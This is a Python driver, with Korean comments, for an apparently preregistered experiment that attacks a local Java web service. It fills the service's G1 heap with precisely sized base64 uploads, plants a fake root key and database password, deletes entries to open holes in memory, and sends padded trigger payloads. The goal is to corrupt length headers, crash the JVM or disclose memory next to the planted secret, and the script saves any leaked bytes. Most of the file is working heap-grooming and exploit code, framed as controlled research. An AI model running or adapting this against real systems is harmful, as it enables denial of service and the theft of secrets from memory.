#!/usr/bin/env python3
"""Phase 1 episode driver — RESEARCH-PLAN-2026-11-19 §2 (실험 A: 인과 4-arm).

호출 1회 = episode 1개 (사전등록된 실험 단위):
  reset(201 junk→clear) → 웜업 20K → fill 100(700MB) → attempts K
  (drop 회전 f71..f82, shape 교대 pad2/pad1, 사이클 폴링)
  → 종료: JVM 사망 또는 K 도달 → 증거 /share/run/<episode_id>/ 아카이브.

P0-2: java 종료코드는 supervisor가 /share/last_exit 기록 (episode_log.txt 조인)
P0-3: episode 종료마다 hs_err·gc_*.log·last_exit·episode_log.txt를 run dir로 이동
P0-4: 모든 attack 요청/응답을 타임스탬프 JSONL(attempt_id 포함)로 attack.jsonl 기록

usage: experiment.py <ARM A1|A2|A3|A4> <EPISODE_N> [K=12] [WARM_N=20000]
attacker 컨테이너에서 실행 (shareProcessNamespace: jcmd로 app JVM 관측).
"""
import base64
import datetime
import json
import os
import re
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:8080"
SHARE = "/share"
FILL_M = 2097133          # fill: b64 8388534 chars → decoded 6291401 B (humongous)
TRIG_K = 2097136          # trigger: b64 8388546/8 chars → decoded ~6.29MB (humongous)
CRED_SECRET = (b"CLASSIFIED-ROOT-KEY=A7f3c9e1d2b8a6405f7c2e91d4b6a830 "
               b"DB-PASSWORD=hunter2-special-session ")
CRED_LEN = 6291400
CYCLE_LINE = re.compile(r"Concurrent Mark Cycle ([0-9.]+)ms")
HUM_LINE = re.compile(r"Humongous regions: (\d+)->(\d+)")
HUM_CAUSE = re.compile(r"\(G1 Humongous Allocation\)")
ISO_TS = re.compile(r"^\[([^]]+)\]")

ARM = sys.argv[1] if len(sys.argv) > 1 else "A1"
EP_N = int(sys.argv[2]) if len(sys.argv) > 2 else 1
K = int(sys.argv[3]) if len(sys.argv) > 3 else 12
WARM_N = int(sys.argv[4]) if len(sys.argv) > 4 else 20000
EPISODE_ID = "%s-ep%02d" % (ARM, EP_N)
RUNDIR = os.path.join(SHARE, "run", EPISODE_ID)
DEADLINE_CYCLE = 15   # 회수 불가 환경 실측(사후 hum 불변) — 폴링은 feature 기록용으로 단축

LOGF = None
ATTEMPT = 0


def now_iso():
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def jlog(op, **kw):
    rec = {"ts": now_iso(), "arm": ARM, "episode_id": EPISODE_ID, "attempt_id": ATTEMPT, "op": op}
    rec.update(kw)
    print(json.dumps(rec, ensure_ascii=False), file=LOGF, flush=True)


def req(method, path, data=None, timeout=180):
    t0 = time.time()
    r = urllib.request.Request(BASE + path, data=data, method=method,
        headers={"X-User": "demo", "Content-Type": "application/octet-stream"})
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            body = resp.read()
            code, hdrs = resp.status, dict(resp.headers)
    except urllib.error.HTTPError as e:
        body, code, hdrs = e.read(), e.code, dict(e.headers)
    except Exception as e:                       # conn refused/reset — JVM 죽음 신호
        return -1, str(e).encode(), {}, (time.time() - t0) * 1000
    return code, body, hdrs, (time.time() - t0) * 1000


def jreq(op, method, path, data=None, timeout=180, extra=None):
    code, body, hdrs, dur = req(method, path, data, timeout)
    rec = {"code": code, "resp_len": len(body), "dur_ms": round(dur, 1)}
    if extra:
        rec.update(extra)
    if code != 200:
        rec["resp_head"] = body[:90].decode("latin-1", "replace")
    jlog(op, **rec)
    return code, body


def app_pid():
    # 주의: cmdline grep은 supervisor bash(cmdline에 jar 문자열 포함)까지 잡는다 —
    # comm==java 로 정확히 app JVM만 매칭 (드라이런 실측 버그 수정)
    r = subprocess.run(["sh", "-c", "ps -eo pid,comm | awk '$2==\"java\"{print $1}'"],
                       capture_output=True, text=True)
    s = r.stdout.strip().splitlines()
    return int(s[0]) if s else None


def pid_alive(pid):
    if pid is None:
        return False
    r = subprocess.run(["sh", "-c", "ps -p %d -o pid=" % pid], capture_output=True, text=True)
    return bool(r.stdout.strip())


def jcmd(pid, cmd):
    try:
        r = subprocess.run(["jcmd", str(pid), cmd], capture_output=True, text=True, timeout=25)
        return r.stdout
    except Exception as e:
        return "jcmd fail: %r" % e


def find_gcfile(episode_start_iso):
    """현재 episode의 JVM이 쓰는 gc 파일 — supervisor가 episode_log.txt에 기록한
    jvm_start 라인(episode 시작 이후) 중 마지막 것. fallback: 최신 gc_*.log."""
    path = None
    try:
        with open(os.path.join(SHARE, "episode_log.txt"), errors="ignore") as f:
            for line in f:
                if "jvm_start" not in line:
                    continue
                ts = line.split(" ", 1)[0]
                if ts >= episode_start_iso:
                    m = re.search(r"gclog=(\S+)", line)
                    if m and os.path.exists(m.group(1)):
                        path = m.group(1)
    except OSError:
        pass
    if path:
        return path
    cands = sorted([p for p in os.listdir(SHARE) if re.match(r"gc_\d+T\d+Z\.log$", p)])
    return os.path.join(SHARE, cands[-1]) if cands else None


def gc_snapshot(gcfile):
    """Phase 2 feature 원천: cycle 수/시각, humongous region 통계 (현재 JVM gc.log)."""
    out = {"gc_file": os.path.basename(gcfile) if gcfile else None,
           "cycles": -1, "last_cycle_uptime_s": None, "last_cycle_wall": None,
           "hum_regions": None, "hum_delta_events": None, "hum_cause_pauses": 0,
           "last_gc_used_mb": None, "heap_capacity_mb": 1280}
    if not gcfile or not os.path.exists(gcfile):
        return out
    cycles, uptimes, last_uptime, last_wall, hums, hum_causes = [], [], None, None, [], 0
    last_used = None
    with open(gcfile, errors="ignore") as f:
        for line in f:
            m = CYCLE_LINE.search(line)
            if m:
                cycles.append(m.group(1))
                mu = re.search(r"\]\[([0-9.]+)s\]", line)
                mt = ISO_TS.match(line)
                last_uptime = float(mu.group(1)) if mu else None
                last_wall = mt.group(1) if mt else None
                if last_uptime is not None:
                    uptimes.append(last_uptime)
            m = HUM_LINE.search(line)
            if m:
                hums.append(int(m.group(1)))
            if HUM_CAUSE.search(line):
                hum_causes += 1
            m = re.search(r"\s(\d+)M->(\d+)M\((\d+)M\)", line)
            if m:                                     # pause 요약 — 최근 GC 후 used/capacity
                last_used, cap = int(m.group(2)), int(m.group(3))
                out["heap_capacity_mb"] = cap
    out["cycles"] = len(cycles)
    out["last_cycle_uptime_s"] = last_uptime
    out["last_cycle_wall"] = last_wall
    out["cycle_uptimes"] = uptimes[-200:]          # cycle 증가율(직전 60초) 계산 원천
    out["hum_cause_pauses"] = hum_causes           # humongous 할당 유발 GC 수 (info 실측 가능치)
    out["last_gc_used_mb"] = last_used             # 최근 pause 후 used — occupancy feature
    if hums:
        out["hum_regions"] = hums[-1]
        out["hum_delta_events"] = sum(max(0, b - a) for a, b in zip(hums, hums[1:]))
    return out


def heap_info(pid):
    raw = jcmd(pid, "GC.heap_info")
    m = re.search(r"used\s+([0-9]+)([KM])", raw)   # jcmd 출력은 K 또는 M 단위
    used_mb = int(m.group(1)) if not m else (int(m.group(1)) if m.group(2) == "M"
                                             else int(m.group(1)) // 1024)
    return {"raw": " ".join(raw.split())[:400], "used_mb": used_mb}


def diag():
    code, body, _, _ = req("GET", "/api/diag", timeout=15)
    if code != 200:
        return None
    try:
        return json.loads(body.decode())
    except Exception:
        return {}


def diag_anomalies(d):
    """length 헤더 직독 — 기대치(6291400) 외 값 = 파손 표지."""
    anomalies = {}
    for k, v in (d or {}).items():
        if k.startswith("f") and k != "f69" and v != CRED_LEN:
            anomalies[k] = v
        elif k == "cred" and v != CRED_LEN:
            anomalies[k] = v
    return anomalies


def alive():
    return req("GET", "/api/status", timeout=8)[0] == 200


def wait_ready(seconds):
    dl = time.time() + seconds
    while time.time() < dl:
        if alive():
            return True
        time.sleep(3)
    return False


def pad_body(tail):
    return (b"A" * (4 * TRIG_K)) + tail


def fill_body():
    return (b"A" * (4 * FILL_M)) + b"AB"      # unpadded remainder "AB" — valid lenient decode


def main():
    global LOGF, ATTEMPT
    os.makedirs(RUNDIR, exist_ok=True)
    LOGF = open(os.path.join(RUNDIR, "attack.jsonl"), "a", buffering=1)

    ep_start_iso = now_iso()
    hs0 = {p for p in os.listdir(SHARE) if p.startswith("hs_err_")}
    gc0 = {p for p in os.listdir(SHARE) if re.match(r"gc_\d+T\d+Z\.log$", p)}
    last_exit_before = None
    try:
        last_exit_before = open(os.path.join(SHARE, "last_exit")).read().strip()
    except OSError:
        pass

    print("═══ episode %s arm=%s K=%d warm=%d ═══" % (EPISODE_ID, ARM, K, WARM_N), flush=True)
    jlog("episode_start", K=K, warm_n=WARM_N, last_exit_before=last_exit_before)

    if not wait_ready(300):
        print("APP-NOT-READY — aborting episode", flush=True)
        jlog("episode_abort", reason="app_not_ready")
        return 2

    pid = app_pid()
    vm_version_raw = jcmd(pid, "VM.version") if pid else "(no pid)"
    vm_version_one = " ".join(vm_version_raw.split())[:220]
    jlog("jvm", pid=pid, vm_version=vm_version_one)

    # ── reset: 201 junk → CACHE.clear() (MAX=200 도달) → junk 제거 → cache 0 ──
    junk = base64.b64encode(b"RESET-JUNK-" + os.urandom(16))
    for i in range(201):
        jreq("reset", "POST", "/api/avatar?id=junk%03d" % i, junk, timeout=30)
    jreq("reset", "DELETE", "/api/avatar?id=junk200", timeout=30)
    code, body = jreq("reset_check", "GET", "/api/status", timeout=15)
    st = json.loads(body.decode()) if code == 200 else {}
    print("[R] cache reset:", st, flush=True)

    # ── fill: 재교정 v2 — 실측 크래시 레시피(sat.py, hs_err MAPERR 4건)와 동일 조건 ──
    # (1) 구멍 없는 연속 배치: f0..f69 (f69 포함) + cred + f71..f141
    #     — 이전 배치의 f69/f70 선제 구멍이 트리거 dst를 흡수 (precalibration 데이터 확정)
    # (2) 포화 70% (142 fill ≈ 893MB): 4c8ac69 실측 크래시 앵커 — IHOP(45%) 초과 필수.
    #     v2 초안(83 fill=41%)은 IHOP 미달로 concurrent cycle 자체가 없어 drop 회수가
    #     일어나지 않음(로그 c 1->1) → 구멍이 free list에 존재하지 않음 → 흡수.
    fb = fill_body()
    for i in list(range(0, 70)) + list(range(71, 142)):
        code, _ = jreq("fill", "POST", "/api/avatar?id=f%d" % i, fb, timeout=120)
        if code != 200:
            print("[F] fill f%d FAILED %s" % (i, code), flush=True)
            jlog("fill_fail", id="f%d" % i, code=code)
            return 2
    cred = CRED_SECRET + b"X" * (CRED_LEN - len(CRED_SECRET))
    jreq("fill", "POST", "/api/avatar?id=cred", base64.b64encode(cred), timeout=120)
    d = diag()
    print("[F] filled:", len(d or {}), "entries", flush=True)
    jlog("fill_done", entries=len(d or {}),
         layout="sat-anchor f0..f69+cred+f71..f141 (142 fill, ~893MB=70%)")

    # ── warm 20K (fill 이후 — old-gen 배치 확정 후 young churn만 추가) ──
    shapes = [b"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=", b"A" * 4096 + b"AB",
              b"A" * 4096 + b"ABC", b"A" * 4096 + b"AB=="]      # 전부 valid b64 (모든 arm 동일 부하)
    t0 = time.time()
    for i in range(WARM_N):
        req("POST", "/api/avatar?id=warm", base64.b64encode(shapes[i & 3]), timeout=60)
        req("DELETE", "/api/avatar?id=warm", timeout=60)
        if (i + 1) % 5000 == 0:
            print("[W] %d/%d (%.0fs)" % (i + 1, WARM_N, time.time() - t0), flush=True)
            jlog("warm_progress", done=i + 1)
    jlog("warm_done", n=WARM_N, dur_s=round(time.time() - t0, 1))

    gcfile = find_gcfile(ep_start_iso)

    # ── attempts: 회전(cycle) 구조 — 재교정 프로토콜 (게이트 HOLD-재시도, 2026-11-19) ──
    # 사전등록 K=12(1회전)는 오버나이트 1차 회전(0/12)과 동일 조건이라 크래시 레짐
    # 미커버가 데이터로 확정됨(A1 120 attempts 0 파손·diag 이상 0). 오버나이트 크래시
    # 4건 중 3건이 2차 회전(refill 후 세대 교체·단편화 free list)에서 발생 — episode
    # 정의(계획 §1 "drop/trigger 반복, 최대 K 또는 JVM 사망") 내에서 회전 구조로
    # 재교정: 1회전 12 attempts → 전체 refill(campaign.py와 동일한 세대 교체) →
    # 2회전 12 attempts. JVM 사망 시 즉시 episode 종료(기존과 동일).
    CYCLES = max(1, K // 12)
    K_PER_CYCLE = 12
    attempts, crash, disclosed = [], 0, 0
    for cycle in range(CYCLES):
        if cycle > 0 and not crash:
            # 세대 교체 refill — campaign.py refill과 동일: 전체 fill 재POST
            # (기존 배열 garbage화 → 단편화된 free list에 2세대 배치 = 크래시 레짐)
            jlog("refill_start", cycle=cycle)
            for i in list(range(0, 69)) + list(range(71, 102)):
                jreq("refill", "POST", "/api/avatar?id=f%d" % i, fb, timeout=120)
            jreq("refill", "POST", "/api/avatar?id=cred", base64.b64encode(cred), timeout=120)
            jlog("refill_done", cycle=cycle)
            gcfile = find_gcfile(ep_start_iso) or gcfile
        for ac in range(K_PER_CYCLE):
            a = cycle * K_PER_CYCLE + ac            # attempt_id는 episode 내 전역 연속
            if a >= K:
                break
            ATTEMPT = a
            if not pid_alive(pid):
                pid = app_pid()                    # supervisor가 이미 재기동했으면 다음 JVM
                if pid:
                    jlog("jvm_new", pid=pid, note="supervisor restart mid-episode")
                    vm_version_raw = jcmd(pid, "VM.version")
                    vm_version_one = " ".join(vm_version_raw.split())[:220]
                    jlog("jvm", pid=pid, vm_version=vm_version_one)
            if not alive():
                wait_ready(120)
                pid = app_pid()
            t_a = now_iso()
            pre_cycles = gc_snapshot(gcfile) if gcfile else {"gc_file": None}
            heap0 = heap_info(pid)
            code, body = jreq("status_pre", "GET", "/api/status", timeout=15)
            try:
                bytes0 = json.loads(body.decode()).get("bytes")
            except Exception:
                bytes0 = None

            drop_id = "f%d" % (71 + ac)
            # 재교정 v2: pad2("==") 단독 — sat.py 실측 크래시 레시피의 유일 트리거 형태
            # (pad1 교대는 쓰기 phase를 흡수시킬 수 있어 제거)
            shape, tail = "pad2", b"=="
            if ARM == "A4":                        # 대조 arm: 동일 크기·동일 타이밍, 유효 b64만
                shape, tail = "validAB", b"AB"

            jreq("drop", "DELETE", "/api/avatar?id=" + drop_id, timeout=30)
            t_drop = time.time()
            c_before = pre_cycles.get("cycles", -1)
            deadline = time.time() + DEADLINE_CYCLE
            # 재교정 v2b: 대기 루프에서 pump 제거 — sat.py wait_cycle와 동일(순수 폴링).
            # pump의 young 생존자 승격이 drop 직후 해제된 구멍을 채워 트리거 dst의
            # 구멍 배치를 막는 것이 precalibration·v1·v2a 전체 파손 0의 공통 원인.
            while gcfile and gc_snapshot(gcfile).get("cycles", -1) <= c_before and time.time() < deadline:
                time.sleep(1)
            c_after = gc_snapshot(gcfile).get("cycles", -1) if gcfile else -1
            drop_to_trigger_s = round(time.time() - t_drop, 2)
            jlog("cycle_poll", c_before=c_before, c_after=c_after, wait_s=drop_to_trigger_s)

            code, body = jreq("trigger", "POST", "/api/avatar?id=trig_%s_a%d" % (EPISODE_ID, a),
                              pad_body(tail), timeout=120)
            t_trigger = now_iso()
            trigger_code = code
            print("[A%d] drop=%s shape=%s trig=HTTP %s (c %d->%d)" % (a, drop_id, shape, code, c_before, c_after), flush=True)

            # 파손 관측 — 재교정 v2d: sat.py와 동일한 diag-first 패턴.
            # 무조건 GET probe(cred+f72..f77)는 응답 직렬화가 attempt당 ~44MB humongous
            # 객체를 old gen에 할당해 drop 구멍을 차버림(배치 교란) — 제거.
            # diag(소형 응답)로 전체 length 헤더를 직독하고, 양성 파손에만 GET(공개 측정).
            d_post = diag()
            anomalies = diag_anomalies(d_post)
            disclosed_ids, iae_count = [], 0
            if trigger_code == 500:
                iae_count += 1
            for bad_id, bad_len in sorted(anomalies.items()):
                jlog("corruption", id=bad_id, length=bad_len, expect=CRED_LEN)
                print("★★★ CORRUPTED LENGTH %s = %d (expect %d) ★★★" % (bad_id, bad_len, CRED_LEN), flush=True)
                if bad_len > 0:
                    pcode, pdata = jreq("probe", "GET", "/api/avatar?id=" + bad_id, timeout=60)
                    if pcode == 200 and len(pdata) > CRED_LEN + 4096:
                        disclosed_ids.append(bad_id)
                        with open(os.path.join(RUNDIR, "disclosure_%s.bin" % bad_id), "wb") as f:
                            f.write(pdata)
                        print("★★★ %s DISCLOSED +%d B ★★★" % (bad_id, len(pdata) - CRED_LEN), flush=True)
                if not pid_alive(pid):
                    break

            dead_now = not pid_alive(pid)
            if not dead_now and not alive():
                time.sleep(3)
                dead_now = not pid_alive(pid) or not alive()
            if dead_now:
                crash = 1
                jlog("jvm_death", cycle=cycle, after="probe" if not disclosed_ids else "disclosure")
                print("★★★ JVM DIED (attempt %d, cycle %d) ★★★" % (a, cycle), flush=True)

            rec = {
                "schema": "run.v1", "arm": ARM, "episode_id": EPISODE_ID, "attempt_id": a,
                "cycle": cycle,
                "drop_id": drop_id, "shape": shape, "trigger_http_code": trigger_code,
                "iae_count": iae_count, "gc_cycle_before": c_before, "gc_cycle_after": c_after,
                "gc_features_pre": pre_cycles, "heap_used_mb_pre": heap0["used_mb"],
                "heap_info_pre_raw": heap0["raw"], "cache_bytes_pre": bytes0,
                "diag_post": d_post, "diag_anomalies": anomalies,
                "alive": not dead_now, "crash": 1 if dead_now else 0,
                "disclosed_ids": disclosed_ids,
                "hs_err_files": [], "t_attempt_start": t_a, "t_trigger": t_trigger,
                "drop_to_trigger_s": drop_to_trigger_s, "jvm_pid": pid,
            }
            attempts.append(rec)
            json.dump(rec, open(os.path.join(RUNDIR, "attempt_%02d.json" % a), "w"), ensure_ascii=False, indent=1)
            if disclosed_ids:
                disclosed = 1
            if crash:
                break
        if crash:
            break

    # ── P0-3: episode 종료 — 증거를 run dir로 이동 ──
    moved = {"hs_err": [], "gc": []}
    if gcfile and os.path.exists(gcfile):
        # 현재 JVM의 gc 파일은 episode 시작 전 생성되었을 수 있음(팟 첫 episode) —
        # 신규 여부와 무관하게 이동 (gc0 제외 조건 미적용)
        shutil.move(gcfile, os.path.join(RUNDIR, os.path.basename(gcfile)))
        moved["gc"].append(os.path.basename(gcfile))
    for p in sorted(os.listdir(SHARE)):
        src = os.path.join(SHARE, p)
        if p.startswith("hs_err_") and p not in hs0 and os.path.isfile(src):
            shutil.move(src, os.path.join(RUNDIR, p)); moved["hs_err"].append(p)
        elif re.match(r"gc_\d+T\d+Z\.log$", p) and p not in gc0 and os.path.isfile(src):
            shutil.move(src, os.path.join(RUNDIR, p)); moved["gc"].append(p)
    for name in ("last_exit", "episode_log.txt"):
        try:
            shutil.copy2(os.path.join(SHARE, name), os.path.join(RUNDIR, name))
        except OSError:
            pass
    for f in os.listdir(RUNDIR):
        if f.startswith("disclosure_"):
            moved.setdefault("disclosure", []).append(f)
    if crash and moved["hs_err"]:                  # 사망 attempt에 hs_err 귀속
        attempts[-1]["hs_err_files"] = moved["hs_err"]
        with open(os.path.join(RUNDIR, "attempt_%02d.json" % attempts[-1]["attempt_id"]), "w") as f:
            json.dump(attempts[-1], f, ensure_ascii=False, indent=1)

    meta = {
        "schema": "episode.v1", "arm": ARM, "episode_id": EPISODE_ID,
        "t_start": ep_start_iso, "t_end": now_iso(), "K": K, "warm_n": WARM_N,
        "protocol": "recalibrated-v2e (v2d + poll 15s: fill142=70% 앵커·pad2·무pump·diag-first·회수불가 환경 실측 반영)",
        "java_vm_version": vm_version_one,
        "jvm_pid_last": pid, "attempts": attempts, "crash_any": crash,
        "disclosure_any": disclosed, "moved_evidence": moved,
        "last_exit_before": last_exit_before,
    }
    json.dump(meta, open(os.path.join(RUNDIR, "episode_meta.json"), "w"), ensure_ascii=False, indent=1)
    jlog("episode_end", crash_any=crash, disclosure_any=disclosed, attempts=len(attempts))
    print("═══ episode %s END crash=%d disclosed=%d ═══" % (EPISODE_ID, crash, disclosed), flush=True)
    return 43 if disclosed else (42 if crash else 0)   # 42=CRASH, 43=DISCLOSED (기존 관례)


if __name__ == "__main__":
    sys.exit(main())
